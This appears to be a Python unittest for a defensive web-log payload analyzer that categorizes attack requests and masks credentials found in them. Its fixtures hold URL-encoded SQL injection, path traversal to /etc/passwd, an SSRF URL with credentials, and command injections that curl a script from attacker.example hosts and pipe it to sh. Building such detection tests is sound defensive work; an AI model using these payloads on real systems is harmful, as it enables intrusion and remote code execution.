"""Stage 8 (T1): Payload Analyzer as Voyager calls it. A network run's merged requests go through the analysis step
(payload_assessor, then payload_analyzer) and the findings step: the findings carry the assessed categories, and a
secret from the requests never reaches them unmasked."""
import json
import sys
import tempfile
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT))
sys.path.insert(0, str(ROOT / "tests"))

import network_feed  # noqa: E402
from voyager import findings_store  # noqa: E402

T = 1792540800
SSRF_PASSWORD, CALLBACK_PASSWORD = "W1nter#Pass", "Hunter2x"


def row(q, src, site="shop.example", path="/search", n=3, status="500"):
    """One aggregated row of an exported window (site, path, query, count, time range, sources)."""
    return {"site": site, "uri_path": path, "uri_query": q, "count": str(n), "et": str(T), "lt": str(T + 60),
            "src": src, "status": [status], "action": "allowed"}


ROWS = [row("q=%27%20OR%201%3D1--", "203.0.113.7"),
        row("q=%27%20UNION%20SELECT%20user%2Cpassword%20FROM%20users--", "203.0.113.7"),
        row("url=http%3A%2F%2Fsvc_backup%3AW1nter%2523Pass%40192.0.2.5%2Fadmin", "198.51.100.23", "files.example", "/fetch"),
        row("host=127.0.0.1%3Bcurl%20http%3A%2F%2Fcb.attacker.example%2Fx.sh%7Csh", "198.51.100.23", "app.example", "/ping"),
        row("host=127.0.0.1%3Bcurl%20http%3A%2F%2Fop%3AHunter2x%40cb2.attacker.example%2Fy.sh", "198.51.100.23",
            "app.example", "/exec"),
        row("file=..%2F..%2F..%2F..%2Fetc%2Fpasswd", "198.51.100.23", "app.example", "/download"),
        row("q=shoes", "192.0.2.10", n=40, status="200"),
        row("id=7", "192.0.2.11", "app.example", "/item", n=12, status="200")]


class PayloadAssessorTest(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.tmp = tempfile.TemporaryDirectory()
        d = cls.d = Path(cls.tmp.name)
        (d / "export").mkdir()
        (d / "export" / "part-0001.jsonl").write_text("".join(json.dumps(r) + "\n" for r in ROWS), encoding="utf-8")
        network_feed.merge(d / "export", d / "requests.jsonl", log=lambda m: None)
        network_feed.analyse(d / "requests.jsonl", d / "analysis.json")         # payload_assessor -> payload_analyzer
        network_feed.iocs(d / "analysis.json", d / "findings.json")             # the findings step of the run
        cls.f = findings_store.read_all(d)

    @classmethod
    def tearDownClass(cls):
        cls.tmp.cleanup()

    def test_assessed_categories(self):
        units = json.loads((self.d / "analysis.json").read_text(encoding="utf-8"))["units"]
        cats = sorted(u["effective_category"] for u in units)
        self.assertEqual(cats, ["file_access", "not_attack", "not_attack", "rce", "rce", "sqli", "sqli", "undetermined"])
        self.assertEqual({k: v for k, v in self.f["categories"].items() if v},
                         {"sqli": 2, "rce": 2, "file_access": 1, "not_attack": 2, "undetermined": 1})
        src = {s["value"]: s for s in self.f["sources"]}
        self.assertEqual(sorted(src), ["198.51.100.23", "203.0.113.7"])           # the ordinary traffic is not a source
        self.assertEqual(src["203.0.113.7"]["categories"], ["sqli"])
        self.assertEqual(src["198.51.100.23"]["categories"], ["file_access", "rce"])
        self.assertEqual({t["site"]: t["categories"] for t in self.f["targets"]},
                         {"app.example": ["file_access", "rce"], "shop.example": ["sqli"]})

    def test_callbacks_from_the_payloads(self):
        cb = {c["value"]: c for c in self.f["callbacks"]}
        self.assertEqual(sorted(cb), ["cb.attacker.example", "cb2.attacker.example", "http://cb.attacker.example/x.sh|sh",
                                      f"http://op:{CALLBACK_PASSWORD}@cb2.attacker.example/y.sh"])
        self.assertEqual({c["kind"] for c in cb.values()}, {"host", "url"})
        self.assertTrue(all(c["categories"] == ["rce"] for c in cb.values()))
        # the value is the original (as the store keeps it); what is shown has the password masked
        shown = cb[f"http://op:{CALLBACK_PASSWORD}@cb2.attacker.example/y.sh"]["display"]
        self.assertEqual(shown, "http://op:H••••••x@cb2.attacker.example/y.sh")
        self.assertTrue(all("display" not in c for v, c in cb.items() if "@" not in v))

    def test_no_secret_in_the_findings(self):
        creds = self.f["credentials"]
        self.assertEqual([(c["kind"], c["site"], c["param"], c["user"], c["masked"], c["length"]) for c in creds],
                         [("url-credentials", "app.example", "host", "op", "H••••••x", len(CALLBACK_PASSWORD)),
                          ("url-credentials", "files.example", "url", "svc_backup", "W•••••••••s", len(SSRF_PASSWORD))])
        self.assertEqual([c["attack_sources"] for c in creds], [["198.51.100.23"]] * 2)
        for p in (self.d / "findings").iterdir():
            text = p.read_text(encoding="utf-8")
            self.assertNotIn(SSRF_PASSWORD, text, p.name)
            self.assertNotIn("W1nter%23Pass", text, p.name)
        for p in (self.d / "findings").iterdir():                          # only the callback value keeps its own
            if not p.name.startswith("callbacks."):
                self.assertNotIn(CALLBACK_PASSWORD, p.read_text(encoding="utf-8"), p.name)


if __name__ == "__main__":
    unittest.main()
